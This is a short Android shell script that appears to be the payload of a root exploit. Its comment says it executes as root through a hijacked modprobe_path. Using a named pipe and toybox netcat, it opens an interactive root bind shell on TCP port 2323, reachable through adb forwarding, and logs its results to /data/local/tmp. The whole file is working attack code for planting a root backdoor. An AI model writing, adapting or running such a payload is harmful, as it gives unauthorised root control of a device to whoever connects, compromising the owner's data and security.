#!/system/bin/sh
# Runs as root via modprobe_path. Starts a root shell listener on TCP 2323
# (connect: adb forward tcp:2323 tcp:2323, then a TCP client).
R=/data/local/tmp/rs_report
exec >> $R 2>&1
echo "=== $(date) ==="
id
rm -f /data/local/tmp/rs_fifo
mkfifo /data/local/tmp/rs_fifo
chmod 666 /data/local/tmp/rs_fifo
(cat /data/local/tmp/rs_fifo | /system/bin/sh -i 2>&1 | toybox nc -l -p 2323 > /data/local/tmp/rs_fifo) &
sleep 1
echo "listener: $(pidof nc) fifo: $(ls -l /data/local/tmp/rs_fifo 2>&1)"
echo done
